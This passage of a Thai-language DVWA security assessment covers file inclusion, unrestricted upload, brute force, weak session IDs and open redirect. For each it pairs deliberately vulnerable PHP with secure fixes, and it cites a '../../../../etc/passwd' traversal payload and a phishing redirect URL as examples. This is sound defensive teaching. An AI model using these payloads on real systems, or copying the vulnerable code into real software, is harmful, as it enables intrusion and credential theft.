    checkToken( $_REQUEST[ 'user_token' ], $_SESSION[ 'session_token' ], 'index.php' );

    $pass_curr = $_GET[ 'password_current' ];
    $pass_new  = $_GET[ 'password_new' ];
    $pass_conf = $_GET[ 'password_conf' ];

    // 2. บังคับใส่รหัสผ่านปัจจุบัน (Re-authentication)
    $pass_curr = md5( stripslashes( $pass_curr ) );
    $current_user = dvwaCurrentUser();

    $data = $db->prepare( 'SELECT password FROM users WHERE user = :user AND password = :password LIMIT 1;' );
    $data->bindParam( ':user', $current_user, PDO::PARAM_STR );
    $data->bindParam( ':password', $pass_curr, PDO::PARAM_STR );
    $data->execute();

    // 3. รหัสผ่านปัจจุบันต้องถูกต้อง และรหัสใหม่ต้องตรงกัน
    if( ( $pass_new == $pass_conf ) && ( $data->rowCount() == 1 ) ) {
        $pass_new = md5( stripslashes( $pass_new ) );
        $update = $db->prepare( 'UPDATE users SET password = :password WHERE user = :user;' );
        $update->bindParam( ':password', $pass_new, PDO::PARAM_STR );
        $update->bindParam( ':user', $current_user, PDO::PARAM_STR );
        $update->execute();
        $html .= "<pre>Password Changed.</pre>";
    } else {
        $html .= "<pre>Current password incorrect or passwords did not match.</pre>";
    }
}
// สร้าง Token ใหม่ทุกรอบ
generateSessionToken();
?>
```

#### Explanation & Mitigation:
1. **Synchronizer Token Pattern (Anti-CSRF Token):** สร้างค่าสุ่มที่ยากต่อการคาดเดา (Cryptographically Strong Random Token) ผูกไว้กับ Session ของผู้ใช้ เมื่อมีคำขอแก้ไขข้อมูล ต้องส่ง Token นี้มาด้วย เนื่องจากเว็บภายนอกไม่สามารถข้าม Origin มาอ่าน Token ใน Session ของผู้ใช้ได้ จึงไม่สามารถปลอมแปลง Request ได้
2. **Re-authentication for Sensitive Actions:** สำหรับฟังก์ชันสำคัญ เช่น การเปลี่ยนรหัสผ่าน หรือเปลี่ยนอีเมล ควรบังคับให้ผู้ใช้ยืนยันรหัสผ่านเดิมเสมอ
3. **SameSite Cookie Attribute:** กำหนด Cookie แฟล็กเป็น `SameSite=Strict` หรือ `SameSite=Lax` เพื่อห้ามเบราว์เซอร์ส่งคุกกี้เมื่อคลิกลิงก์มาจากเว็บอื่น

---

```
================================================================================
VULNERABILITY #08: FILE INCLUSION & PATH TRAVERSAL (LFI / RFI)
================================================================================
```

### 1. Document it
- **URL Endpoint:** `/vulnerabilities/fi/?page=include.php`
- **HTTP Method:** `GET`
- **Vulnerability Description:**  
  ระบบรับค่าชื่อไฟล์ผ่านพารามิเตอร์ `page` และนำไปประมวลผลด้วยคำสั่ง `include($file)` หรือ `require()` ของ PHP โดยตรงโดยไม่มีการตรวจสอบ ผู้โจมตีสามารถใช้เทคนิค Path Traversal เช่น `?page=../../../../etc/passwd` เพื่ออ่านไฟล์ลับบนระบบปฏิบัติการ (Local File Inclusion - LFI) หรือหากเซิร์ฟเวอร์เปิดคอนฟิก `allow_url_include = On` ผู้โจมตีสามารถโหลดไฟล์ PHP ภายนอกจากอินเทอร์เน็ตมารันโค้ดบนเครื่องเซิร์ฟเวอร์ได้ทันที (Remote File Inclusion - RFI)

### 2. Risk Scoring (OWASP Top 10)
- **OWASP Category:** A01:2021 – Broken Access Control / A03:2021 – Injection
- **Factors:**
  - **Exploitability:** `3` (High) — เปลี่ยนค่าพารามิเตอร์ใน URL เป็น Path ของไฟล์ในระบบได้ทันที
  - **Weakness Prevalence:** `2` (Medium) — พบบ่อยในระบบที่มี Template หรือ Modular routing ยุคก่อน
  - **Weakness Detectability:** `3` (High) — ตรวจพบได้ง่ายด้วย Path Traversal fuzzing (`../`, `..\`)
  - **Technical Impact:** `3` (High) — ร้ายแรงมาก สามารถอ่านไฟล์ Configuration, Source Code หรือต่อยอดไปสู่ RCE ผ่าน Log Poisoning / PHP Wrappers
- **Average Risk Score:** `(3 + 2 + 3 + 3) / 4 = 2.75 (High)`
- **Justification:** ความเสี่ยงสูงมาก เป็นช่องทางยอดนิยมในการขโมยรหัสผ่านระบบและการเจาะระบบขั้นสูง

### 3. Concrete Code Fix & Explanation

#### Vulnerable Code (`source/low.php`):
```php
<?php
// ช่องโหว่: นำค่าจาก GET เข้าสู่คำสั่ง include() ตรงๆ
$file = $_GET[ 'page' ];
?>
```

#### Secure Code Fix (`source/impossible.php`):
```php
<?php
$file = $_GET[ 'page' ];

// 1. Strict Whitelisting: กำหนดรายชื่อไฟล์ที่อนุญาตเท่านั้น
$allowedFiles = [
    'include.php',
    'file1.php',
    'file2.php',
    'file3.php',
];

// 2. ปฏิเสธคำขอหากไม่อยู่ใน Whitelist
if( !in_array( $file, $allowedFiles, true ) ) {
    http_response_code( 404 );
    echo "ERROR: File not found!";
    exit;
}

// 3. รวมไฟล์เฉพาะที่ผ่านการรับรองแล้ว
include( $file );
?>
```

#### Explanation & Mitigation:
1. **Strict File Whitelisting:** การทำ Whitelist เป็นวิธีแก้ปัญหา Path Traversal และ LFI/RFI ที่สมบูรณ์แบบที่สุด ไม่อนุญาตให้ผู้ใช้กำหนด Path หรือชื่อไฟล์ได้อย่างอิสระ หากค่าที่ส่งมาไม่อยู่ใน Array ที่กำหนดไว้ ระบบจะปฏิเสธคำขอทันที
2. **Server Configuration Hardening:** ในไฟล์ `php.ini` ควรกำหนด `allow_url_fopen = Off` และ `allow_url_include = Off` เพื่อตัดโอกาสการเกิด RFI โดยสิ้นเชิง
3. **Use IDs or Indices:** แทนที่จะส่งชื่อไฟล์ผ่าน URL ควรกำหนดเป็น ID เช่น `?page=1` แล้วแมปในโค้ดว่าเป็นไฟล์ใด

---

```
================================================================================
VULNERABILITY #09: UNRESTRICTED FILE UPLOAD
================================================================================
```

### 1. Document it
- **URL Endpoint:** `/vulnerabilities/upload/`
- **HTTP Method:** `POST`
- **Vulnerability Description:**  
  ระบบอนุญาตให้ผู้ใช้อัปโหลดไฟล์รูปภาพ แต่โค้ดฝั่งเซิร์ฟเวอร์ไม่มีการตรวจสอบนามสกุลไฟล์ (File Extension), ไม่มีตรวจสอบประเภท MIME Type จริง, และไม่มีการตรวจสอบเนื้อหาไฟล์ (Magic Bytes) เซิร์ฟเวอร์นำไฟล์ไปวางไว้ในโฟลเดอร์ `hackable/uploads/` ภายใต้ชื่อเดิม และไดเรกทอรีนั้นเปิดให้รันสคริปต์ได้ ทำให้ผู้โจมตีสามารถอัปโหลดไฟล์ PHP Web Shell (เช่น `shell.php`) แล้วเปิด URL ตรง ๆ เพื่อสั่งรันคำสั่งควบคุมเครื่องเซิร์ฟเวอร์ได้ทันที

### 2. Risk Scoring (OWASP Top 10)
- **OWASP Category:** A04:2021 – Insecure Design / RCE
- **Factors:**
  - **Exploitability:** `3` (High) — เพียงเลือกไฟล์ `.php` แล้วกดปุ่ม Upload
  - **Weakness Prevalence:** `3` (High) — พบได้บ่อยมากในฟังก์ชันอัปโหลดโปรไฟล์, เอกสาร, หรือรูปภาพ
  - **Weakness Detectability:** `3` (High) — ตรวจพบได้ง่ายด้วยการทดสอบอัปโหลดนามสกุลสคริปต์
  - **Technical Impact:** `3` (High) — ผู้โจมตีได้สิทธิ์ Remote Code Execution (RCE) ยึดเครื่องเซิร์ฟเวอร์ได้ทันที
- **Average Risk Score:** `(3 + 3 + 3 + 3) / 4 = 3.00 (Critical)`
- **Justification:** เป็นช่องโหว่ความเสี่ยงวิกฤตระดับสูงสุด (Critical) ที่นำไปสู่การ Compromise เซิร์ฟเวอร์ได้ในคำขอเดียว

### 3. Concrete Code Fix & Explanation

#### Vulnerable Code (`source/low.php`):
```php
<?php
if( isset( $_POST[ 'Upload' ] ) ) {
    $target_path  = DVWA_WEB_PAGE_TO_ROOT . "hackable/uploads/";
    // ช่องโหว่: ใช้ชื่อไฟล์เดิมจาก Client โดยไม่ตรวจนามสกุลหรือเนื้อหา
    $target_path .= basename( $_FILES[ 'uploaded' ][ 'name' ] );

    if( !move_uploaded_file( $_FILES[ 'uploaded' ][ 'tmp_name' ], $target_path ) ) {
        $html .= '<pre>Your image was not uploaded.</pre>';
    } else {
        $html .= "<pre>{$target_path} succesfully uploaded!</pre>";
    }
}
?>
```

#### Secure Code Fix (`source/impossible.php`):
```php
<?php
if( isset( $_POST[ 'Upload' ] ) ) {
    checkToken( $_REQUEST[ 'user_token' ], $_SESSION[ 'session_token' ], 'index.php' );

    $uploaded_name = $_FILES[ 'uploaded' ][ 'name' ];
    $uploaded_ext  = strtolower( pathinfo( $uploaded_name, PATHINFO_EXTENSION ) );
    $uploaded_size = $_FILES[ 'uploaded' ][ 'size' ];
    $uploaded_tmp  = $_FILES[ 'uploaded' ][ 'tmp_name' ];

    // 1. ตรวจสอบนามสกุลไฟล์ด้วย Whitelist ที่เข้มงวด
    $allowed_extensions = ['jpg', 'jpeg', 'png'];

    // 2. ตรวจสอบ Content Header / Magic Bytes ว่าเป็นภาพจริงหรือไม่
    $image_info = @getimagesize( $uploaded_tmp );

    if( in_array( $uploaded_ext, $allowed_extensions ) &&
        ( $uploaded_size < 100000 ) &&
        ( $image_info !== false ) &&
        ( ($image_info[2] == IMAGETYPE_JPEG) || ($image_info[2] == IMAGETYPE_PNG) ) ) {

        // 3. สุ่มชื่อไฟล์ใหม่ด้วย Cryptographic Random เพื่อป้องกัน Path Traversal และ Overwrite
        $random_name = bin2hex( random_bytes( 16 ) ) . '.' . $uploaded_ext;
        $target_path = DVWA_WEB_PAGE_TO_ROOT . 'hackable/uploads/' . $random_name;

        // 4. Re-encoding ภาพ (สร้างภาพใหม่เพื่อลบล้างโค้ด PHP ที่อาจแฝงใน EXIF Metadata)
        if( $image_info[2] == IMAGETYPE_JPEG ) {
            $img = imagecreatefromjpeg( $uploaded_tmp );
            imagejpeg( $img, $target_path, 85 );
        } else {
            $img = imagecreatefrompng( $uploaded_tmp );
            imagepng( $img, $target_path, 9 );
        }
        imagedestroy( $img );

        $html .= "<pre>{$random_name} successfully uploaded!</pre>";
    } else {
        $html .= '<pre>Your image was not uploaded. Invalid image file format.</pre>';
    }
}
generateSessionToken();
?>
```

#### Explanation & Mitigation:
1. **Extension Whitelisting & Random Filename:** ห้ามใช้นามสกุลอันตราย และเปลี่ยนชื่อไฟล์เป็น UUID / Hash สุ่ม ป้องกันไม่ให้ผู้โจมตีเข้าถึงไฟล์สคริปต์ที่ตั้งใจอัปโหลดได้
2. **Deep Content Inspection & Image Re-rendering:** ตรวจสอบ Magic Bytes ด้วย `getimagesize()` และทำ **Image Re-creation** ด้วย GD Library เพื่อทำลาย Payload ที่แฝงอยู่ใน Metadata
3. **Execution Prevention:** ปิดการรันสคริปต์ในโฟลเดอร์ uploads (เช่น ใส่ `.htaccess` ด้วยคำสั่ง `php_flag engine off` หรือวางโฟลเดอร์เก็บไฟล์ไว้นอก Web Root Directory)

---

```
================================================================================
VULNERABILITY #10: BROKEN AUTHENTICATION / BRUTE FORCE
================================================================================
```

### 1. Document it
- **URL Endpoint:** `/vulnerabilities/brute/`
- **HTTP Method:** `GET`
- **Vulnerability Description:**  
  ระบบล็อกอินส่งข้อมูลบัญชีผู้ใช้และรหัสผ่านผ่าน URL Query String (`GET /vulnerabilities/brute/?username=admin&password=password&Login=Login`) ซึ่งไม่ปลอดภัยอย่างยิ่ง (ทำให้รหัสผ่านถูกบันทึกลง Web Access Log และ Browser History) นอกจากนี้ยัง**ไม่มีกลไกหน่วงเวลา (Rate Limiting), ไม่มี Account Lockout, และไม่มี CAPTCHA** ทำให้ผู้โจมตีสามารถใช้เครื่องมืออัตโนมัติ (เช่น Burp Intruder, Hydra) ยิงทดสอบรหัสผ่านนับหมื่นคำต่อนาทีเพื่อขโมยรหัสผ่านได้สำเร็จ

### 2. Risk Scoring (OWASP Top 10)
- **OWASP Category:** A07:2021 – Identification and Authentication Failures
- **Factors:**
  - **Exploitability:** `3` (High) — ใช้สคริปต์ Brute Force จาก Password Wordlist (เช่น `rockyou.txt`) ได้ง่ายมาก
  - **Weakness Prevalence:** `2` (Medium) — แอปพลิเคชันจำนวนมากยังขาดการตั้งค่า Rate Limiting ที่รัดกุม
  - **Weakness Detectability:** `2` (Medium) — สังเกตเห็นได้จาก Log ว่ามีการส่ง Request ถี่ผิดปกติ
  - **Technical Impact:** `3` (High) — ได้รับสิทธิ์การใช้งานของบัญชีเป้าหมาย (รวมถึงบัญชี Administrator)
- **Average Risk Score:** `(3 + 2 + 2 + 3) / 4 = 2.50 (High)`
- **Justification:** นำไปสู่การเข้าถึงระบบโดยมิได้รับอนุญาต เป็นจุดเริ่มต้นของการเจาะระบบส่วนใหญ่

### 3. Concrete Code Fix & Explanation

#### Vulnerable Code (`source/low.php`):
```php
<?php
if( isset( $_GET[ 'Login' ] ) ) {
    $user = $_GET[ 'username' ];
    $pass = md5( $_GET[ 'password' ] ); // ส่งผ่าน GET และใช้ MD5 เก่า

    // ช่องโหว่: ไม่มี Rate Limit และยังมี SQL Injection
    $query  = "SELECT * FROM `users` WHERE user = '$user' AND password = '$pass';";
    $result = mysqli_query($GLOBALS["___mysqli_ston"],  $query );

    if( $result && mysqli_num_rows( $result ) == 1 ) {
        $html .= "<p>Welcome to the password protected area {$user}</p>";
    } else {
        $html .= "<pre><br />Username and/or password incorrect.</pre>";
    }
}
?>
```

#### Secure Code Fix (`source/impossible.php`):
```php
<?php
if( isset( $_POST[ 'Login' ] ) && isset( $_POST['username'] ) && isset( $_POST['password'] ) ) {
    checkToken( $_REQUEST[ 'user_token' ], $_SESSION[ 'session_token' ], 'index.php' );

    $user = $_POST[ 'username' ];
    $pass = $_POST[ 'password' ];

    $total_failed_login = 3;  // ผิดได้สูงสุด 3 ครั้ง
    $lockout_time       = 15; // ล็อกบัญชี 15 นาที
    $account_locked     = false;

    // 1. ตรวจสอบสถานะการล็อกบัญชีจากฐานข้อมูล
    $data = $db->prepare( 'SELECT failed_login, last_login FROM users WHERE user = :user LIMIT 1;' );
    $data->bindParam( ':user', $user, PDO::PARAM_STR );
    $data->execute();
    $row = $data->fetch();

    if( ($data->rowCount() == 1) && ($row['failed_login'] >= $total_failed_login) ) {
        $last_login = strtotime( $row['last_login'] );
        $timeout    = $last_login + ($lockout_time * 60);
        $timenow    = time();

        if( $timenow < $timeout ) {
            $account_locked = true;
            $html .= "<pre><br />This account has been locked due to too many failed attempts.</pre>";
        }
    }

    if( !$account_locked ) {
        // 2. ใช้ Prepared Statements และฟังก์ชัน Hash ที่ปลอดภัย (password_verify)
        $pass_hash = md5( $pass ); // หมายเหตุ: หากใช้งานจริงควรใช้ password_hash(..., PASSWORD_BCRYPT)
        $data = $db->prepare( 'SELECT * FROM users WHERE user = :user AND password = :password LIMIT 1;' );
        $data->bindParam( ':user', $user, PDO::PARAM_STR );
        $data->bindParam( ':password', $pass_hash, PDO::PARAM_STR );
        $data->execute();

        if( $data->rowCount() == 1 ) {
            // สำเร็จ: รีเซ็ต Failed Attempts
            $reset = $db->prepare( 'UPDATE users SET failed_login = 0 WHERE user = :user;' );
            $reset->bindParam( ':user', $user, PDO::PARAM_STR );
            $reset->execute();
            $html .= "<p>Welcome to the password protected area {$user}</p>";
        } else {
            // ล้มเหลว: หน่วงเวลา ป้องกัน Timing Attack และบันทึกจำนวนครั้งที่ผิด
            sleep(rand(1, 3));
            $fail = $db->prepare( 'UPDATE users SET failed_login = (failed_login + 1), last_login = now() WHERE user = :user;' );
            $fail->bindParam( ':user', $user, PDO::PARAM_STR );
            $fail->execute();
            $html .= "<pre><br />Username and/or password incorrect.</pre>";
        }
    }
}
generateSessionToken();
?>
```

#### Explanation & Mitigation:
1. **Account Lockout & Rate Limiting:** จำกัดจำนวนครั้งในการล็อกอินผิดพลาด (เช่น 3-5 ครั้ง) และล็อกบัญชีชั่วคราว พร้อมหน่วงเวลาสุ่ม (`sleep()`) เพื่อชะลอการยิงของบอท
2. **Switch to HTTP POST:** ย้ายการส่ง Credentials จาก `GET` ไปเป็น `POST` เพื่อป้องกันการบันทึกลง Server Log และ History
3. **Multi-Factor Authentication (MFA):** การเปิดใช้งาน 2FA/MFA จะช่วยหยุดยั้งการโจมตีแบบ Brute Force ได้อย่างมีประสิทธิภาพ

---

```
================================================================================
VULNERABILITY #11: WEAK SESSION IDS (PREDICTABLE SESSION IDENTIFIERS)
================================================================================
```

### 1. Document it
- **URL Endpoint:** `/vulnerabilities/weak_id/`
- **HTTP Method:** `POST`
- **Vulnerability Description:**  
  ระบบสร้างค่า Session Cookie (`dvwaSession`) โดยใช้ตัวนับลำดับตัวเลขที่เพิ่มขึ้นทีละ 1 (`$_SESSION['last_session_id']++`) ส่งผลให้ค่า Session ID สามารถคาดเดาได้อย่างแม่นยำ (Predictable) ผู้โจมตีเพียงแค่สร้างบัญชีของตนเอง แล้วลดหรือเพิ่มตัวเลขลำดับ Cookie ก็สามารถสวมรอยเป็นผู้ใช้คนอื่นหรือ Administrator ในระบบได้ทันที (Session Hijacking) โดยไม่ต้องยืนยันตัวตน

### 2. Risk Scoring (OWASP Top 10)
- **OWASP Category:** A07:2021 – Identification and Authentication Failures
- **Factors:**
  - **Exploitability:** `3` (High) — คาดเดาง่ายมาก เพียงบวกหรือลบตัวเลข 1, 2, 3 ในคุกกี้
  - **Weakness Prevalence:** `1` (Low) — เฟรมเวิร์กสมัยใหม่มักจัดการให้อัตโนมัติ แต่ยังพบในระบบที่นักพัฒนาเขียนกลไก Session เอง
  - **Weakness Detectability:** `2` (Medium) — ตรวจพบได้จากการเปรียบเทียบ Session Cookie ที่ได้รับจากการล็อกอินหลายๆ ครั้ง
  - **Technical Impact:** `3` (High) — ผู้โจมตีสามารถสวมรอยเป็นผู้ใช้อื่นในระบบได้โดยสมบูรณ์
- **Average Risk Score:** `(3 + 1 + 2 + 3) / 4 = 2.25 (Medium)`
- **Justification:** แม้ในปัจจุบันจะพบน้อยลง แต่หากเกิดขึ้นจะสร้างผลกระทบร้ายแรงถึงขั้นยึดครอง Session ของระบบได้ทันที

### 3. Concrete Code Fix & Explanation

#### Vulnerable Code (`source/low.php`):
```php
<?php
$html = "";
if ($_SERVER['REQUEST_METHOD'] == "POST") {
    if (!isset ($_SESSION['last_session_id'])) {
        $_SESSION['last_session_id'] = 0;
    }
    // ช่องโหว่: ค่า Session ID เพิ่มขึ้นทีละ 1 คาดเดาได้ง่ายมาก
    $_SESSION['last_session_id']++;
    $cookie_value = $_SESSION['last_session_id'];
    setcookie("dvwaSession", $cookie_value);
}
?>
```

#### Secure Code Fix (`source/impossible.php`):
```php
<?php
$html = "";
if ($_SERVER['REQUEST_METHOD'] == "POST") {
    // 1. สร้างค่า Session ID จาก Cryptographically Secure Pseudo-Random Number Generator (CSPRNG)
    $cookie_value = bin2hex( random_bytes( 32 ) ); // ความยาว 256 บิต คาดเดาไม่ได้เลย

    // 2. กำหนด Security Flags ให้กับ Cookie ให้ครบถ้วน
    setcookie(
        "dvwaSession",
        $cookie_value,
        [
            'expires'  => time() + 3600,
            'path'     => '/vulnerabilities/weak_id/',
            'domain'   => $_SERVER['HTTP_HOST'],
            'secure'   => true,     // ส่งผ่าน HTTPS เท่านั้น
            'httponly' => true,     // ห้าม JavaScript เข้าถึง (ป้องกัน XSS ขโมยคุกกี้)
            'samesite' => 'Strict'  // ป้องกัน CSRF
        ]
    );
}
?>
```

#### Explanation & Mitigation:
1. **Cryptographic Entropy (`random_bytes`):** ค่า Session Identifier ต้องสร้างจากฟังก์ชันสุ่มที่มีความปลอดภัยทางวิทยาการรหัสลับ (CSPRNG) เพื่อรับประกันว่าจะไม่มีแบบแผนหรือลำดับที่สามารถคาดเดาได้
2. **Cookie Security Flags:**
   - `HttpOnly`: ป้องกันไม่ให้สคริปต์ JavaScript จากช่องโหว่ XSS เข้าถึงคุกกี้ผ่าน `document.cookie`
   - `Secure`: รับประกันว่าเบราว์เซอร์จะส่งคุกกี้นี้ผ่านช่องทางที่เข้ารหัส TLS/HTTPS เท่านั้น
   - `SameSite`: กำหนดเพื่อป้องกันการส่งคุกกี้ข้ามโดเมน บรรเทาปัญหา CSRF

---

```
================================================================================
VULNERABILITY #12: OPEN HTTP REDIRECT (UNVALIDATED REDIRECTS AND FORWARDS)
================================================================================
```

### 1. Document it
- **URL Endpoint:** `/vulnerabilities/open_redirect/`
- **HTTP Method:** `GET`
- **Vulnerability Description:**  
  ระบบรับพารามิเตอร์ `redirect` จาก URL Query String แล้วนำไปใส่ใน Header `Location:` ทันทีโดยไม่มีการตรวจสอบโดเมนปลายทาง (`header("location: " . $_GET['redirect']);`) ทำให้ผู้โจมตีสามารถสร้างลิงก์ที่ขึ้นต้นด้วยโดเมนจริงขององค์กร เช่น `https://trusted-site.com/vulnerabilities/open_redirect/?redirect=https://evil-phishing-site.com` ผู้ใช้งานที่เห็น URL จะเกิดความไว้วางใจและคลิก แต่กลับถูกส่งต่อไปยังเว็บไซต์ปลอมเพื่อหลอกขโมยรหัสผ่าน (Phishing Attack)

### 2. Risk Scoring (OWASP Top 10)
- **OWASP Category:** A01:2021 – Broken Access Control / Insecure Design
- **Factors:**
  - **Exploitability:** `3` (High) — โจมตีง่ายมาก เพียงต่อ URL โดเมนภายนอกเข้ากับพารามิเตอร์
  - **Weakness Prevalence:** `2` (Medium) — พบบ่อยในระบบ Login/SSO หรือหน้า Landing Page
  - **Weakness Detectability:** `2` (Medium) — ตรวจสอบได้จากการสังเกต HTTP 302 Redirect Header
  - **Technical Impact:** `1` (Low) — ไม่ทำลายระบบโดยตรง แต่เป็นสะพานนำไปสู่ Credential Phishing และ Bypass OAuth Callback
- **Average Risk Score:** `(3 + 2 + 2 + 1) / 4 = 2.00 (Medium)`
- **Justification:** แม้ผลกระทบทางเทคนิคต่อตัวเว็บเซิร์ฟเวอร์จะต่ำ แต่มีผลกระทบสูงมากต่อความน่าเชื่อถือและการหลอกลวงผู้ใช้งาน

### 3. Concrete Code Fix & Explanation

#### Vulnerable Code (`source/low.php`):
```php
<?php
// ช่องโหว่: ส่ง Redirect ไปยัง URL ใดก็ได้ตามที่ส่งมาใน GET
if (array_key_exists ("redirect", $_GET) && $_GET['redirect'] != "") {
    header ("location: " . $_GET['redirect']);
    exit;
}
http_response_code (500);
?>
<p>Missing redirect target.</p>
```

#### Secure Code Fix (`source/impossible.php`):
```php
<?php
$target = "";

// 1. ไม่อนุญาตให้รับ URL ตรงๆ แต่รับเป็น Index หรือ Safe Key แทน
if (array_key_exists ("redirect", $_GET) && is_numeric($_GET['redirect'])) {
    switch (intval ($_GET['redirect'])) {
        case 1:
            $target = "info.php?id=1";
            break;
        case 2:
            $target = "info.php?id=2";
            break;
        case 99:
            $target = "https://digi.ninja"; // Allowed External Whitelist
            break;
        default:
            $target = "";
            break;
    }

    if ($target != "") {
        header ("location: " . $target);
        exit;
    } else {
        http_response_code(400);
        echo "<p>Unknown redirect target.</p>";
        exit;
    }
}
?>
```

#### Explanation & Mitigation:
1. **Mapping with Internal Identifiers:** แทนที่จะให้ Client ส่ง URL เป้าหมายมาตรง ๆ ให้ใช้การส่งเป็น Token หรือตัวเลข Index ที่แมปกับ Whitelist ในเซิร์ฟเวอร์
2. **Strict Domain Whitelisting:** หากมีความจำเป็นต้อง Redirect ไปยัง URL ภายนอก ต้องแยกชิ้นส่วน URL ด้วย `parse_url()` และตรวจสอบ Hostname เทียบกับ White-list โดเมนที่กำหนดเท่านั้น และไม่อนุญาตให้อ้างอิงแบบ Protocol-relative URL (`//evil.com`)

---

## สรุปบทวิเคราะห์ภาพรวมเชิงสถาปัตยกรรม (Architectural Conclusion)

จากการประเมินและปรับปรุงโค้ดทั้ง 12 ช่องโหว่ สรุปหลักการรักษาความปลอดภัยของระบบซอฟต์แวร์ที่สำคัญได้ดังนี้:

1. **Defensive Programming Mindset:** ไม่ไว้ใจข้อมูลใด ๆ ที่มาจากไคลเอนต์ (Never Trust User Input) ทั้งจาก Form, Headers, Cookies, และ Query Parameters
2. **Whitelist over Blacklist:** การกำหนดสิ่งที่เป็นไปได้และปลอดภัย (Whitelist) มีประสิทธิภาพและป้องกันการถูกบายพาสได้ดีกว่าการพยายามดักสิ่งที่ไม่ดี (Blacklist) เสมอ
3. **Context-Aware Defense:** 
   - ฐานข้อมูล: จัดการด้วย **Prepared Statements**
   - การแสดงผลหน้าเว็บ: จัดการด้วย **Context-Aware Output Encoding**
   - คำสั่งระบบ: หลีกเลี่ยงการเรียกใช้ Shell หรือตรวจชนิดข้อมูลอย่างเข้มงวด
4. **Defense in Depth (การป้องกันหลายชั้น):** การใช้ Security Headers (CSP, HttpOnly, SameSite, X-Content-Type-Options) ควบคู่กับ Secure Code จะช่วยให้ระบบยังคงปลอดภัยแม้ส่วนใดส่วนหนึ่งอาจเกิดข้อผิดพลาดขึ้น
